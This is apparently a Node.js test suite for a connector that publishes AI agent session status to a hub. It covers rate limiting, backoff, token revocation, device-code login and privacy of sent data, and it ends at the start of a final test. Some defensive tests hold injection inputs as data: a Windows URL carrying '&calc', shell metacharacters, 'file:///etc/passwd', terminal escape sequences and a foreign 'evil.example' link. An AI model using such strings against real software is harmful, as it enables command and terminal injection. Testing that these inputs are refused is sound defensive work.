import test from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { startDevHub, devLogin, postDeviceForm, openStream, getJson, pairDevice } from './hub-helpers.mjs';

const require = createRequire(import.meta.url);
const { startPublisher, join, makeOpenBrowser, revokeSelf, setPrivate, parseRetryAfter, CONNECTOR_VERSION } = require('../lib/publisher.js');
const { writeConfig, readConfig } = require('../lib/terrarium-config.js');

const DEV = 'ab'.repeat(32), ACCT = 'cd'.repeat(32);
const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'pub-test-'));
const snap = (n = 1, extra = {}) => ({
  at: 1, usage: { five_hour: 9 }, version: 'x',
  sessions: Array.from({ length: n }, (_, i) => ({ id: 'sess-' + i, name: 'n' + i, project: 'secret-proj', cwd: '/Users/me/secret', status: 'working', tool: 'Bash', parentId: null, updatedAt: 1, ...extra })),
});
function mkCfg(dir, over = {}) {
  writeConfig(dir, { hub: 'http://127.0.0.1:9', token: 'trd_secrettoken1234', viewToken: 'trv_v', deviceId: 'd', islandId: 'i',
    islandName: 'Sunny Fox', accountSecret: ACCT, deviceSecret: DEV, ...over });
}
// Fake clock + manual timer: run(ms) advances time in 500 ms steps, flushing the pending tick each step.
function rig(dir, handler, snapshotRef, { random = 0.5 } = {}) {
  const clock = { t: 1_000_000 };
  const calls = [], logs = [];
  let pending = null;
  const fetch = async (url, opts) => { calls.push({ t: clock.t, url, opts, body: opts.body === undefined ? null : JSON.parse(opts.body) }); return handler(calls.length, calls[calls.length - 1]); };
  const pub = startPublisher({
    getSnapshot: () => snapshotRef.v, dir, fetch, log: (l) => logs.push(l), now: () => clock.t,
    setTimer: (fn) => { pending = fn; return 1; }, clearTimer: () => { pending = null; }, random: () => random,
  });
  const step = async () => { const fn = pending; pending = null; if (fn) await fn(); };
  const run = async (ms) => { for (let e = 0; e < ms; e += 500) { clock.t += 500; await step(); } };
  return { clock, calls, logs, pub, step, run };
}
// the v1 hub's yes
const ok = (extra = {}) => ({ status: 200, headers: { get: () => null }, json: async () => ({ accepted: true, private: false, ...extra }) });

// Node's fetch throws TypeError('fetch failed') with the system code on cause, not on the error itself.
const refused = () => new TypeError('fetch failed', { cause: Object.assign(new Error('connect ECONNREFUSED'), { code: 'ECONNREFUSED' }) });

test('sends only when the view changes, at most twice a second', async () => {
  const dir = tmp(); mkCfg(dir);
  const ref = { v: snap(1) };
  const r = rig(dir, ok, ref);
  await r.step();
  assert.equal(r.calls.length, 1);
  assert.equal(r.calls[0].body.seq, 0);
  assert.equal(r.calls[0].url, 'http://127.0.0.1:9/api/v1/agents');
  assert.deepEqual(r.calls[0].body.vendors, ['claude']);
  assert.equal(r.calls[0].opts.headers.authorization, 'Bearer trd_secrettoken1234');
  assert.equal(r.calls[0].opts.headers['x-terrarium-connector'], CONNECTOR_VERSION);
  assert.match(CONNECTOR_VERSION, /^\d+\.\d+\.\d+$/);
  await r.run(5000);
  assert.equal(r.calls.length, 1, 'unchanged view is not resent');
  ref.v = snap(2);
  await r.run(500);
  assert.equal(r.calls.length, 2);
  assert.equal(r.calls[1].body.seq, 1);
  ref.v = snap(3); await r.step(); // same instant: rate limited
  assert.equal(r.calls.length, 2);
  await r.run(500);
  assert.equal(r.calls.length, 3);
  r.pub.stop();
});

test('heartbeat every 30 s', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, ok, { v: snap(1) });
  await r.step();
  await r.run(29500);
  assert.equal(r.calls.length, 1);
  await r.run(1000);
  assert.equal(r.calls.length, 2);
  assert.equal(r.calls[1].t - r.calls[0].t >= 30000, true);
  r.pub.stop();
});

test('401 marks revoked and stops', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => ({ status: 401, headers: { get: () => null } }), { v: snap(1) });
  await r.step();
  assert.equal(r.pub.state().state, 'revoked');
  assert.equal(readConfig(dir).revoked, true);
  await r.run(60000);
  assert.equal(r.calls.length, 1);
  r.pub.stop();
  // already-revoked config never sends
  const dir2 = tmp(); mkCfg(dir2, { revoked: true });
  const r2 = rig(dir2, ok, { v: snap(1) });
  await r2.run(5000);
  assert.equal(r2.calls.length, 0);
  assert.equal(r2.pub.state().state, 'revoked');
  r2.pub.stop();
});

test('network errors back off up to 15 s and recover; failed send keeps its seq', async () => {
  const dir = tmp(); mkCfg(dir);
  let up = false;
  const r = rig(dir, (n) => { if (!up) { if (n % 2) throw new Error('boom'); return { status: 503, headers: { get: () => null } }; } return ok(); }, { v: snap(1) });
  await r.step();
  for (let i = 0; i < 400 && r.calls.length < 8; i++) await r.run(500);
  assert.equal(r.calls.length, 8);
  const gaps = r.calls.slice(1).map((c, i) => (c.t - r.calls[i].t) / 1000);
  const want = [2, 4, 8, 15, 15, 15, 15];
  gaps.forEach((g, i) => assert.ok(g >= want[i] * 0.8 - 0.01 && g <= want[i] * 1.2 + 0.5, `gap ${i}: ${g} vs ${want[i]}`));
  assert.ok(r.calls.every((c) => c.body.seq === 0), 'seq not advanced by failures');
  assert.equal(r.pub.state().state, 'offline');
  assert.ok(r.logs.filter((l) => /unreachable/.test(l)).length <= 1, 'one log line per state change');
  up = true;
  for (let i = 0; i < 400 && r.pub.state().state !== 'sending'; i++) await r.run(500);
  assert.equal(r.pub.state().state, 'sending');
  assert.equal(r.calls.at(-1).body.seq, 0);
  r.pub.stop();
});

test('429 waits for Retry-After', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, (n) => n === 1 ? { status: 429, headers: { get: () => '10' } } : ok(), { v: snap(1) });
  await r.step();
  await r.run(9500);
  assert.equal(r.calls.length, 1);
  await r.run(1000);
  assert.equal(r.calls.length, 2);
  r.pub.stop();
});

test('while the hub says private the heartbeat is 10 s, so agents are back soon after private is turned off', async () => {
  const dir = tmp(); mkCfg(dir);
  let priv = true;
  const r = rig(dir, () => ok({ private: priv }), { v: snap(3) });
  await r.step();
  assert.equal(r.pub.state().state, 'private');
  assert.equal(r.pub.state().private, true);
  assert.equal(r.calls[0].body.agents.length, 3, 'the agents are still sent; the hub hides them');
  await r.run(9500);
  assert.equal(r.calls.length, 1);
  await r.run(500);
  assert.equal(r.calls.length, 2, 'beat after 10 s');
  priv = false; // the owner turns private off on the hub: the next beat (<= 10 s) brings the agents back
  await r.run(10000);
  assert.equal(r.calls.length, 3);
  assert.equal(r.pub.state().state, 'sending');
  await r.run(29500);
  assert.equal(r.calls.length, 3, 'back to a 30 s beat');
  await r.run(500);
  assert.equal(r.calls.length, 4);
  r.pub.stop();
});

test('body never contains usage or cwd', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, ok, { v: snap(2) });
  await r.step();
  const raw = r.calls[0].opts.body;
  for (const bad of ['five_hour', 'usage', 'cwd', '/Users/me', 'secret', 'sess-0', 'n0', 'trd_', 'Bash', DEV, ACCT]) assert.ok(!raw.includes(bad), bad);
  assert.deepEqual(Object.keys(r.calls[0].body).sort(), ['agents', 'seq', 'v', 'vendors']);
  r.pub.stop();
});

test('rereads config on change: a re-join applies without restart', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, ok, { v: snap(2) });
  await r.step();
  assert.equal(r.calls[0].body.agents.length, 2);
  const k0 = r.calls[0].body.agents[0].key;
  mkCfg(dir, { token: 'trd_other', deviceSecret: 'ef'.repeat(32) });
  fs.utimesSync(path.join(dir, 'config.json'), new Date(), new Date(Date.now() + 5000));
  await r.run(2500);
  assert.equal(r.calls.at(-1).opts.headers.authorization, 'Bearer trd_other');
  assert.notEqual(r.calls.at(-1).body.agents[0].key, k0, 'the new device secret makes new keys');
  r.pub.stop();
});

test('no config means off and nothing is sent', async () => {
  const r = rig(tmp(), ok, { v: snap(1) });
  await r.run(3000);
  assert.equal(r.calls.length, 0);
  assert.deepEqual({ ...r.pub.state(), instance: null }, { state: 'off', private: false, hub: null, island: null, deviceId: null, instance: null, lastOkAt: null, lastAttemptAt: null, lastErr: null, failures: 0, nextRetryAt: null, minConnector: null });
  r.pub.stop();
});

test('join refuses http hubs that are not localhost', async () => {
  let called = false;
  await assert.rejects(join('http://example.com', { dir: tmp(), fetch: async () => { called = true; }, log() {} }), /https/);
  assert.equal(called, false);
});

const TOKEN_REPLY = (o = {}) => ({ token: 'trd_SECRETSECRET', viewToken: 'trv_VIEW', deviceId: 'dev1', islandId: 'isl1', islandName: 'Sunny Fox', accountSecret: 'EF'.repeat(32), ...o });
function fakeHub(script) {
  const seen = [], bodies = [];
  const fetch = async (url, opts) => {
    seen.push(url); bodies.push(opts && opts.body);
    const j = (status, body) => ({ status, json: async () => body });
    if (url.endsWith('/api/v1/device/start')) return j(200, { device_code: 'DC', user_code: 'KHMT-BQXP', verification_uri: 'https://hub.example/device', expires_in: 600, interval: 5 });
    return script(seen.filter((u) => u.endsWith('/token')).length, j);
  };
  return { fetch, seen, bodies };
}

test('join stores the token 0600 and prints only the code and link', async () => {
  const dir = path.join(tmp(), 'cfg');
  const logs = [], sleeps = [], opened = [];
  const h = fakeHub((n, j) => n === 1 ? j(428, { error: 'authorization_pending' }) : n === 2 ? j(429, { error: 'slow_down' }) : j(200, TOKEN_REPLY()));
  const cfg = await join('https://hub.example/', { dir, fetch: h.fetch, log: (l) => logs.push(l), openBrowser: (u) => opened.push(u), sleep: async (ms) => { sleeps.push(ms); } });
  assert.deepEqual(sleeps, [5000, 5000, 10000]);
  assert.deepEqual(opened, ['https://hub.example/device']);
  const out = logs.join('\n');
  assert.match(out, /KHMT-BQXP/); assert.match(out, /hub\.example\/device/);
  assert.ok(!out.includes('trd_') && !out.includes('SECRETSECRET') && !out.includes('EFEF'));
  assert.match(out, /Connected to island "Sunny Fox"/);
  assert.equal(fs.statSync(path.join(dir, 'config.json')).mode & 0o777, 0o600);
  const saved = readConfig(dir);
  assert.deepEqual(saved, cfg);
  assert.equal(saved.token, 'trd_SECRETSECRET'); assert.equal(saved.hub, 'https://hub.example');
  assert.deepEqual(Object.keys(saved).sort(), ['accountSecret', 'deviceId', 'deviceSecret', 'hub', 'islandId', 'islandName', 'token', 'viewToken']);
  assert.equal(saved.deviceId, 'dev1'); assert.equal(saved.islandId, 'isl1'); assert.equal(saved.islandName, 'Sunny Fox');
  assert.equal(saved.viewToken, 'trv_VIEW'); assert.equal(saved.accountSecret, 'ef'.repeat(32));
  assert.match(saved.deviceSecret, /^[0-9a-f]{64}$/);
  assert.ok(!h.bodies.some((b) => b && b.includes(saved.deviceSecret)), 'the device secret never leaves');
});

test('join reports a full hub clearly', async () => {
  for (const [error, re] of [['hub_full', /hub is full/], ['access_denied', /denied/]]) {
    const h = fakeHub((n, j) => j(403, { error }));
    await assert.rejects(join('https://hub.example', { dir: path.join(tmp(), 'c'), fetch: h.fetch, log() {}, openBrowser() {}, sleep: async () => {} }), re);
  }
});

test('join stops polling and writes nothing once shouldStop says so', async () => {
  const dir = path.join(tmp(), 'c');
  const h = fakeHub((n, j) => j(200, TOKEN_REPLY()));
  await assert.rejects(join('https://hub.example', { dir, fetch: h.fetch, log() {}, openBrowser() {}, sleep: async () => {}, shouldStop: () => true }), /cancelled/);
  assert.equal(readConfig(dir), null);
});

test('join reports expired, denied', async () => {
  for (const [status, re] of [[410, /expired/], [403, /denied/]]) {
    const dir = path.join(tmp(), 'c');
    const h = fakeHub((n, j) => j(status, { error: 'x' }));
    await assert.rejects(join('https://hub.example', { dir, fetch: h.fetch, log() {}, openBrowser() {}, sleep: async () => {} }), re);
    assert.equal(readConfig(dir), null);
  }
});

test('integration: join + approve + the publisher\'s agents show up on the island stream', async () => {
  const h = await startDevHub();
  const dir = path.join(tmp(), 'cfg');
  let pub, stream;
  try {
    const login = await devLogin(h.url, 'ann@example.com', 'Ann');
    const logs = [];
    const joined = join(h.url, { dir, log: (l) => logs.push(l), openBrowser() {}, sleep: async () => { await new Promise((r) => setTimeout(r, 20)); } });
    let code;
    for (let i = 0; i < 100 && !code; i++) { await new Promise((r) => setTimeout(r, 20)); code = logs.map((l) => /([BCDFGHJKLMNPQRSTVWXZ]{4}-[BCDFGHJKLMNPQRSTVWXZ]{4})/.exec(l)).find(Boolean); }
    assert.ok(code, 'code printed');
    assert.equal((await postDeviceForm(h.url, login, { user_code: code[1], action: 'approve' })).status, 200);
    const cfg = await joined;
    assert.equal(cfg.hub, h.url);
    assert.equal(cfg.islandId, login.islandId);
    assert.ok(logs.some((l) => l === `Connected to island "${cfg.islandName}"`), logs.join('\n'));
    // the device got the hub's default name, never this machine's hostname (SEC-19)
    const me = await getJson(h.url, '/api/v1/me', login);
    assert.equal(me.devices.length, 1);
    assert.notEqual(me.devices[0].name, os.hostname());
    assert.match(me.devices[0].name, /^(Mac|Windows|Linux|Other) 1$/);

    stream = await openStream(h.url, login.cookie, { watch: cfg.islandId });
    assert.equal(stream.status, 200);
    pub = startPublisher({ getSnapshot: () => snap(3), dir, log() {} });
    const got = await stream.until((e) => e.event === 'island' && Array.isArray(e.data.agents) && e.data.agents.length === 3, 5000);
    assert.equal(got.data.id, cfg.islandId);
    assert.equal(got.data.state, 'online');
    for (const a of got.data.agents) assert.equal(a.state, 'working');
    assert.ok(!stream.text().includes('secret'), 'no project name or path reaches a viewer');
    assert.equal(pub.state().state, 'sending');
  } finally {
    if (pub) pub.stop();
    if (stream) stream.close();
    await h.close();
  }
});

test('join refuses a verification_uri on another origin', async () => {
  for (const uri of ['https://evil.example/device', 'not a url', 'http://hub.example/device']) {
    const opened = [], logs = [];
    const dir = path.join(tmp(), 'c');
    const h = fakeHub((n, j) => j(200, TOKEN_REPLY()));
    const f = async (url, o) => { const r = await h.fetch(url, o); if (url.endsWith('/start')) { const b = await r.json(); b.verification_uri = uri; return { status: 200, json: async () => b }; } return r; };
    await assert.rejects(join('https://hub.example', { dir, fetch: f, log: (l) => logs.push(l), openBrowser: (u) => opened.push(u), sleep: async () => {} }), /another site/, uri);
    assert.equal(opened.length, 0, uri);
    assert.ok(!logs.join('\n').includes('evil'), 'the foreign link is never printed');
    assert.equal(h.seen.filter((u) => u.endsWith('/token')).length, 0, 'no polling');
    assert.equal(readConfig(dir), null);
  }
  const opened = [];
  const h = fakeHub((n, j) => j(200, TOKEN_REPLY()));
  await join('https://hub.example', { dir: path.join(tmp(), 'c'), fetch: h.fetch, log() {}, openBrowser: (u) => opened.push(u), sleep: async () => {} });
  assert.deepEqual(opened, ['https://hub.example/device']);
});

test('join never sends the hostname; the device name on the hub is the default', async () => {
  const h = fakeHub((n, j) => j(200, TOKEN_REPLY()));
  await join('https://hub.example', { dir: path.join(tmp(), 'c'), fetch: h.fetch, log() {}, openBrowser() {}, sleep: async () => {}, platform: 'darwin' });
  const start = JSON.parse(h.bodies[h.seen.findIndex((u) => u.endsWith('/api/v1/device/start'))]);
  assert.deepEqual(start, { os: 'macos', connector: CONNECTOR_VERSION });
  for (const b of h.bodies) if (b) assert.ok(!b.includes(os.hostname()), 'hostname sent: ' + b);
  const other = fakeHub((n, j) => j(200, TOKEN_REPLY()));
  await join('https://hub.example', { dir: path.join(tmp(), 'c'), fetch: other.fetch, log() {}, openBrowser() {}, sleep: async () => {}, platform: 'sunos' });
  assert.equal(JSON.parse(other.bodies[0]).os, 'other');
});

test('join refuses a token reply without an account secret', async () => {
  const dir = path.join(tmp(), 'c');
  const h = fakeHub((n, j) => j(200, TOKEN_REPLY({ accountSecret: undefined })));
  await assert.rejects(join('https://hub.example', { dir, fetch: h.fetch, log() {}, openBrowser() {}, sleep: async () => {} }), /unexpected reply/);
  assert.equal(readConfig(dir), null);
});

test('default openBrowser: no shell, refuses metacharacters', () => {
  const run = (platform, url) => { const calls = []; const ok = makeOpenBrowser({ platform, spawn: (c, a) => { calls.push([c, a]); return { on() {}, unref() {} }; } })(url); return { ok, calls }; };
  let r = run('win32', 'https://hub.example/device?x&calc');
  assert.equal(r.ok, false); assert.equal(r.calls.length, 0);
  for (const bad of ['https://h/a|b', 'https://h/a^b', 'https://h/a"b', 'https://h/%41', 'https://h/a b', 'file:///etc/passwd']) assert.equal(run('win32', bad).ok, false, bad);
  r = run('win32', 'https://hub.example/device');
  assert.deepEqual(r.calls, [['rundll32', ['url.dll,FileProtocolHandler', 'https://hub.example/device']]]);
  assert.deepEqual(run('darwin', 'https://hub.example/device').calls, [['open', ['https://hub.example/device']]]);
  assert.deepEqual(run('linux', 'https://hub.example/device').calls, [['xdg-open', ['https://hub.example/device']]]);
});

test('an old config with salt and share is read without crashing and asks to join again', async () => {
  const dir = tmp();
  writeConfig(dir, { hub: 'http://127.0.0.1:9', token: 'trd_old', deviceId: 'd', islandId: 'i', salt: 'ab'.repeat(32), share: 'co-ban', private: false, projects: ['secret-proj'] });
  const r = rig(dir, ok, { v: snap(1) });
  await r.step();
  await r.run(5000);
  assert.equal(r.calls.length, 0);
  assert.equal(r.pub.state().state, 'off', 'off: the local page offers to join');
  assert.equal(r.logs.filter((l) => /run join again/.test(l)).length, 1, 'logged once, not every tick');
  assert.ok(!r.logs.some((l) => /publisher error/.test(l)));
  // joining again brings it up without a restart
  mkCfg(dir);
  fs.utimesSync(path.join(dir, 'config.json'), new Date(), new Date(Date.now() + 9000));
  await r.run(3000);
  assert.equal(r.calls.length, 1);
  r.pub.stop();
});

test('join clamps the hub-provided interval to 1..60 s and expires_in to 1800 s', async () => {
  const run = async (start) => {
    const sleeps = [];
    const fetch = async (url) => {
      const j = (status, body) => ({ status, json: async () => body });
      if (url.endsWith('/api/v1/device/start')) return j(200, { device_code: 'DC', user_code: 'AAAA-BBBB', verification_uri: 'https://hub.example/device', ...start });
      return j(428, {});
    };
    await assert.rejects(join('https://hub.example', { dir: path.join(tmp(), 'c'), fetch, log() {}, openBrowser() {}, sleep: async (ms) => { sleeps.push(ms); } }), /expired/);
    return sleeps;
  };
  for (const interval of [-1, 0, 0.001]) {
    const s = await run({ interval, expires_in: 10 });
    assert.ok(s.every((ms) => ms >= 1000), `interval ${interval}: ${s.slice(0, 3)}`);
  }
  assert.ok((await run({ interval: 'abc', expires_in: 10 })).every((ms) => ms === 5000), 'non-number -> 5');
  assert.ok((await run({ interval: 9999, expires_in: 10 })).every((ms) => ms === 60000), 'capped at 60');
  const big = await run({ interval: 60, expires_in: 1e9 });
  assert.ok(big.length <= 32, 'expires_in capped at 1800 s, got ' + big.length);
  const low = await run({ interval: 60, expires_in: 0 });
  assert.ok(low.length >= 10 && low.length <= 12, 'expires_in < 1 -> 600 s, got ' + low.length);
});

test('join strips control characters from hub-provided strings before printing', async () => {
  const logs = [];
  const fetch = async (url) => {
    const j = (status, body) => ({ status, json: async () => body });
    if (url.endsWith('/api/v1/device/start')) return j(200, { device_code: 'DC', user_code: 'AB\x1b[2JCD\x07', verification_uri: 'https://hub.example/\x1b]0;pwn\x07device\x9b', expires_in: 600, interval: 5 });
    return j(200, TOKEN_REPLY({ islandName: 'Isl\x1b[2Jand\x07' }));
  };
  await join('https://hub.example', { dir: path.join(tmp(), 'c'), fetch, log: (l) => logs.push(l), openBrowser() {}, sleep: async () => {} });
  const out = logs.join('\n');
  assert.ok(!/[\x00-\x09\x0b-\x1f\x7f-\x9f]/.test(out), 'no control chars (newlines from log joins excepted)');
  assert.match(out, /AB\[2JCD/);
});

const status = (s, body) => ({ status: s, headers: { get: () => null }, json: async () => body })

test('a 401 for an old token does not revoke a newer config', async () => {
  const dir = tmp(); mkCfg(dir)
  let release
  const gate = new Promise((r) => { release = r })
  const r = rig(dir, async (n) => { if (n === 1) { await gate; return status(401) } return ok() }, { v: snap(1) })
  const first = r.step()   // first send is held open
  await new Promise((res) => setImmediate(res))
  writeConfig(dir, { ...readConfig(dir), token: 'trd_newtoken5678' })
  release(); await first
  assert.equal(readConfig(dir).revoked, undefined)
  assert.notEqual(r.pub.state().state, 'revoked')
  await r.run(2500)
  assert.ok(r.calls.length >= 2)
  assert.equal(r.calls.at(-1).opts.headers.authorization, 'Bearer trd_newtoken5678')
  r.pub.stop()
})

test('403 login_required pauses without marking revoked', async () => {
  const dir = tmp(); mkCfg(dir)
  let phase = 'locked'
  const r = rig(dir, () => phase === 'locked' ? status(403, { error: 'login_required' }) : ok(), { v: snap(1) })
  await r.step()
  assert.equal(r.pub.state().state, 'paused')
  assert.equal(readConfig(dir).revoked, undefined)
  await r.run(59500)
  assert.equal(r.calls.length, 1, 'no resend before 60 s')
  phase = 'ok'
  await r.run(500)
  assert.equal(r.calls.length, 2)
  assert.equal(r.pub.state().state, 'sending')
  assert.equal(r.logs.filter((l) => /sign in/.test(l)).length, 1)
  assert.ok(r.logs.some((l) => l === 'terrarium: sign in to http://127.0.0.1:9 again to resume publishing'))
  r.pub.stop()
})

test('a 403 without login_required behaves like a server error', async () => {
  const dir = tmp(); mkCfg(dir)
  const r = rig(dir, () => status(403, { error: 'other' }), { v: snap(1) })
  await r.step()
  assert.equal(r.pub.state().state, 'offline')
  r.pub.stop()
})

const joinHub = (extra) => {
  const calls = []
  const fetch = async (url, opts) => {
    calls.push({ url, opts, fileExists: extra && extra.dir ? readConfig(extra.dir) : null })
    const j = (s, b) => ({ status: s, json: async () => b })
    if (url.endsWith('/api/v1/device/start')) return j(200, { device_code: 'DC', user_code: 'KHMT-BQXP', verification_uri: 'https://hub.example/device', expires_in: 600, interval: 5 })
    if (url.endsWith('/api/v1/device/token')) return j(200, TOKEN_REPLY({ token: 'trd_new', deviceId: 'dn', islandId: 'in' }))
    return { status: 204 }
  }
  return { fetch, calls }
}

test('join revokes the previous token on the hub', async () => {
  const dir = tmp(); mkCfg(dir, { hub: 'https://old.example', token: 'trd_old' })
  const h = joinHub({ dir })
  await join('https://hub.example', { dir, fetch: h.fetch, log() {}, openBrowser() {}, sleep: async () => {} })
  const rev = h.calls.filter((c) => c.url.endsWith('/api/v1/device/revoke'))
  assert.equal(rev.length, 1)
  assert.equal(rev[0].url, 'https://old.example/api/v1/device/revoke')
  assert.equal(rev[0].opts.method, 'POST')
  assert.equal(rev[0].opts.headers.authorization, 'Bearer trd_old')
  assert.equal(rev[0].fileExists.token, 'trd_new', 'the new config was written before the old token was revoked')
  assert.equal(h.calls.at(-1), rev[0])
})

test('join with no previous config revokes nothing', async () => {
  const dir = tmp()
  const h = joinHub()
  await join('https://hub.example', { dir, fetch: h.fetch, log() {}, openBrowser() {}, sleep: async () => {} })
  assert.equal(h.calls.filter((c) => c.url.endsWith('/device/revoke')).length, 0)
  // a previously revoked config is not revoked again
  const dir2 = tmp(); mkCfg(dir2, { token: 'trd_old', revoked: true })
  const h2 = joinHub()
  await join('https://hub.example', { dir: dir2, fetch: h2.fetch, log() {}, openBrowser() {}, sleep: async () => {} })
  assert.equal(h2.calls.filter((c) => c.url.endsWith('/device/revoke')).length, 0)
})

test('revokeSelf says ok (2xx), gone (401) or failed (anything else), and never throws', async () => {
  const answer = (status) => async () => ({ status })
  assert.equal(await revokeSelf('https://hub.example', 'trd_x', { fetch: answer(200) }), 'ok')
  assert.equal(await revokeSelf('https://hub.example', 'trd_x', { fetch: answer(204) }), 'ok')
  assert.equal(await revokeSelf('https://hub.example', 'trd_x', { fetch: answer(401) }), 'gone')
  assert.equal(await revokeSelf('https://hub.example', 'trd_x', { fetch: answer(403) }), 'failed')
  assert.equal(await revokeSelf('https://hub.example', 'trd_x', { fetch: answer(500) }), 'failed')
  assert.equal(await revokeSelf('https://hub.example', 'trd_x', { fetch: async () => { throw new Error('offline') } }), 'failed')
  assert.equal(await revokeSelf('http://hub.example', 'trd_x', { fetch: answer(200) }), 'failed', 'invalid hub url')
  assert.equal(await revokeSelf('https://hub.example', '', { fetch: answer(200) }), 'failed', 'no token')
})

// --- publish reply contract (H4, L2, L12) ---
const ack = (body) => ({ status: 200, headers: { get: () => null }, json: async () => body, text: async () => JSON.stringify(body) });
const reject = (status, text) => ({ status, headers: { get: () => null }, text: async () => text, json: async () => { throw new Error('not json'); } });

test('every publish carries the instance header; the body is exactly packet v1', async () => {
  const dir = tmp(); mkCfg(dir);
  const ref = { v: snap(1) };
  const a = rig(dir, ok, ref), b = rig(dir, ok, ref);
  await a.step(); await b.step();
  ref.v = snap(2);
  await a.run(500);
  assert.equal(a.calls.length, 2);
  const ha = a.calls.map((c) => c.opts.headers['x-terrarium-instance']);
  const hb = b.calls[0].opts.headers['x-terrarium-instance'];
  assert.match(ha[0], /^[0-9a-f]{16}$/);
  assert.equal(ha[1], ha[0], 'same instance for every send of one publisher');
  assert.match(hb, /^[0-9a-f]{16}$/);
  assert.notEqual(hb, ha[0], 'two publishers have two instances');
  for (const c of [...a.calls, ...b.calls]) assert.deepEqual(Object.keys(c.body).sort(), ['agents', 'seq', 'v', 'vendors']);
  a.pub.stop(); b.pub.stop();
});

test('a 204 is not the v1 hub\'s answer and is not counted as sent', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => ({ status: 204, headers: { get: () => null } }), { v: snap(1) });
  await r.step();
  assert.notEqual(r.pub.state().state, 'sending');
  assert.equal(r.pub.state().lastOkAt, null);
  r.pub.stop();
});

test('200 {accepted:true} counts as accepted; seq goes up', async () => {
  const dir = tmp(); mkCfg(dir);
  const ref = { v: snap(1) };
  const r = rig(dir, () => ack({ accepted: true }), ref);
  await r.step();
  assert.equal(r.pub.state().state, 'sending');
  await r.run(5000);
  assert.equal(r.calls.length, 1, 'accepted view is not resent');
  ref.v = snap(2); await r.run(500);
  assert.equal(r.calls.length, 2);
  assert.equal(r.calls[1].body.seq, 1);
  r.pub.stop();
});

test("200 {accepted:false, reason:'stale_seq', seq:41} resumes at 42", async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, (n) => n <= 2 ? ack({ accepted: false, reason: 'stale_seq', seq: 41 }) : ack({ accepted: true }), { v: snap(1) });
  await r.step();
  assert.equal(r.calls[0].body.seq, 0);
  await r.run(500);
  assert.equal(r.calls.length, 2, 'resent at the next tick');
  assert.equal(r.calls[1].body.seq, 42);
  await r.run(9500);
  assert.equal(r.calls.length, 2, 'a second stale_seq within 10 s does not resend at once');
  await r.run(500);
  assert.equal(r.calls.length, 3);
  assert.equal(r.calls[2].body.seq, 42);
  assert.equal(r.pub.state().state, 'sending');
  r.pub.stop();
});

test("200 {accepted:false, reason:'other_instance'} stands by and retries after 30 s", async () => {
  const dir = tmp(); mkCfg(dir);
  let owner = false;
  const r = rig(dir, () => owner ? ack({ accepted: true }) : ack({ accepted: false, reason: 'other_instance' }), { v: snap(1) });
  await r.step();
  assert.equal(r.pub.state().state, 'standby');
  assert.ok(r.logs.some((l) => /another terrarium server on this machine/.test(l)));
  const seq0 = r.calls[0].body.seq;
  await r.run(29500);
  assert.equal(r.calls.length, 1, 'nothing sent before 30 s');
  owner = true;
  await r.run(500);
  assert.equal(r.calls.length, 2, 'retried at 30 s');
  assert.equal(r.calls[1].t - r.calls[0].t, 30000);
  assert.equal(r.calls[1].body.seq, seq0, 'seq kept while standing by');
  assert.equal(r.pub.state().state, 'sending');
  r.pub.stop();
});

test('a 400 is not a success: rejected, logged with the reason, retried after 15 s, seq unchanged', async () => {
  const dir = tmp(); mkCfg(dir);
  let bad = true;
  const r = rig(dir, () => bad ? reject(400, 'bad packet: duplicate id') : ok(), { v: snap(1) });
  await r.step();
  assert.equal(r.pub.state().state, 'rejected');
  assert.ok(r.logs.some((l) => l.includes('terrarium: hub rejected the packet (400: duplicate id)')), r.logs.join('\n'));
  await r.run(14500);
  assert.equal(r.calls.length, 1, 'not resent before 15 s');
  await r.run(500);
  assert.equal(r.calls.length, 2, 'unchanged view is resent after 15 s');
  assert.equal(r.calls[1].body.seq, r.calls[0].body.seq);
  assert.equal(r.logs.filter((l) => /hub rejected the packet/.test(l)).length, 2, 'logged every time');
  bad = false;
  await r.run(15000);
  assert.equal(r.calls.length, 3);
  assert.equal(r.calls[2].body.seq, r.calls[0].body.seq);
  assert.equal(r.pub.state().state, 'sending');
  r.pub.stop();
});

test('a 413 is handled like a 400', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => reject(413, 'payload too large'), { v: snap(1) });
  await r.step();
  assert.equal(r.pub.state().state, 'rejected');
  assert.ok(r.logs.some((l) => l.includes('terrarium: hub rejected the packet (413: payload too large)')), r.logs.join('\n'));
  await r.run(14500);
  assert.equal(r.calls.length, 1);
  await r.run(500);
  assert.equal(r.calls.length, 2);
  assert.equal(r.calls[1].body.seq, r.calls[0].body.seq);
  r.pub.stop();
});

// --- quick recovery, safe leave (L7-L11) ---
// A real hung socket keeps the process alive; AbortSignal.timeout's timer does not, so without the interval node would
// end the file while the request waits and cancel the remaining tests.
const hang = (url, opts) => new Promise((_, rej) => {
  const keep = setInterval(() => {}, 1000);
  opts.signal.addEventListener('abort', () => { clearInterval(keep); rej(opts.signal.reason); });
});

test('a clock jump (sleep) resends at once and forgets the backoff', async () => {
  const dir = tmp(); mkCfg(dir);
  let up = false;
  const r = rig(dir, () => { if (!up) throw new Error('boom'); return ok(); }, { v: snap(1) });
  await r.step();
  for (let i = 0; i < 400 && r.calls.length < 5; i++) await r.run(500);
  assert.equal(r.calls.length, 5);
  r.clock.t += 20 * 60 * 1000;
  await r.step();
  assert.equal(r.calls.length, 6, 'sent on the first tick after waking');
  assert.ok(r.logs.includes('terrarium: woke up; resending'));
  await r.run(2500);
  assert.equal(r.calls.length, 7, 'the backoff starts again from 2 s');
  // an unchanged view that was already sent is sent again after a wake, before the heartbeat is due
  up = true;
  for (let i = 0; i < 100 && r.pub.state().state !== 'sending'; i++) await r.run(500);
  const n = r.calls.length;
  await r.run(5000);
  assert.equal(r.calls.length, n);
  r.clock.t += 11000;
  await r.step();
  assert.equal(r.calls.length, n + 1);
  r.pub.stop();
});

test('paused re-checks every 60 s', async () => {
  const dir = tmp(); mkCfg(dir);
